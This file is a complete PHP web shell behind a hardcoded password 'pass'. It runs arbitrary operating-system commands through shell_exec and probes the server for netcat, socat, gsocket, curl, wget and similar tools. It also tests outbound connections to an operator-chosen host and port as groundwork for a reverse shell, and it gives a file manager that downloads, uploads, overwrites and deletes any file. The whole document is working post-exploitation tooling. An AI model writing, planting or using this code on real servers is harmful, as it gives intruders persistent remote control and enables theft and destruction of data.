<?php
// shell.php?p=pass
$PASS='pass';
session_start();
if(isset($_POST['p'])&&$_POST['p']===$PASS)$_SESSION['ok']=1;
if(empty($_SESSION['ok'])){echo '<form method=post><input name=p type=password><button>go</button></form>';exit;}

$c=$_GET['c']??'';
$d=$_GET['d']??getcwd();

function h($s){return htmlspecialchars($s,ENT_QUOTES);}

// ---- EXEC ----
if($c!==''){
  echo '<pre>'.h(shell_exec($c.' 2>&1')).'</pre>';
}

// ---- DETECT TOOLS ----
if(isset($_GET['tools'])){
  foreach(['nc','ncat','netcat','socat','gsocket','bash','curl','wget','python3','perl'] as $t){
    $p=trim((string)shell_exec("which $t 2>/dev/null"));
    echo "$t: ".($p?h($p):'<b>NO</b>')."<br>";
  }
  echo "disabled: ".ini_get('disable_functions')."<br>";
  exit;
}

// ---- REVERSE CONNECT TEST ----
if(isset($_POST['rhost'])){
  $h=$_POST['rhost'];$p=(int)$_POST['rport'];
  $fp=@fsockopen($h,$p,$e,$s,3);
  echo $fp?"CONNECT OK $h:$p":"FAIL $h:$p ($s)";
  if($fp)fclose($fp);
  exit;
}

// ---- FILE MANAGER ----
if(isset($_GET['dl'])){header('Content-Type: application/octet-stream');header('Content-Disposition: attachment; filename="'.basename($_GET['dl']).'"');readfile($_GET['dl']);exit;}
if(isset($_POST['up'])){
  move_uploaded_file($_FILES['f']['tmp_name'],rtrim($d,'/').'/'.$_FILES['f']['name']);
  header("Location: ?d=".urlencode($d));exit;
}
if(isset($_POST['save'])){
  file_put_contents($_POST['file'],$_POST['data']);
  header("Location: ?d=".urlencode($d));exit;
}
if(isset($_GET['rm'])){@unlink($_GET['rm']);header("Location: ?d=".urlencode($d));exit;}
if(isset($_GET['mkdir'])){@mkdir(rtrim($d,'/').'/'.$_GET['mkdir']);header("Location: ?d=".urlencode($d));exit;}

echo '<h3>'.h($d).'</h3>';
echo '<a href="?d='.urlencode(dirname($d)).'">..</a> | ';
echo '<a href="?tools=1">tools</a> | ';
echo '<a href="?d='.urlencode($d).'">refresh</a><hr>';

echo '<form method=post><input name=cmd placeholder=cmd><button>exec</button></form>';
echo '<form method=post><input name=rhost placeholder=ip><input name=rport placeholder=port size=5><button>revtest</button></form>';
echo '<form method=post enctype=multipart/form-data><input type=file name=f><button name=up>upload</button></form>';
echo '<form method=get><input name=mkdir placeholder=foldername><input type=hidden name=d value="'.h($d).'"><button>mkdir</button></form><hr>';

foreach(scandir($d) as $f){
  if($f=='.'||$f=='..')continue;
  $p=rtrim($d,'/').'/'.$f;
  if(is_dir($p)) echo '<a href="?d='.urlencode($p).'">[D] '.h($f).'</a><br>';
  else echo '<a href="?dl='.urlencode($p).'">'.h($f).'</a> ('.filesize($p).'b) <a href="?rm='.urlencode($p).'&d='.urlencode($d).'">x</a><br>';
}
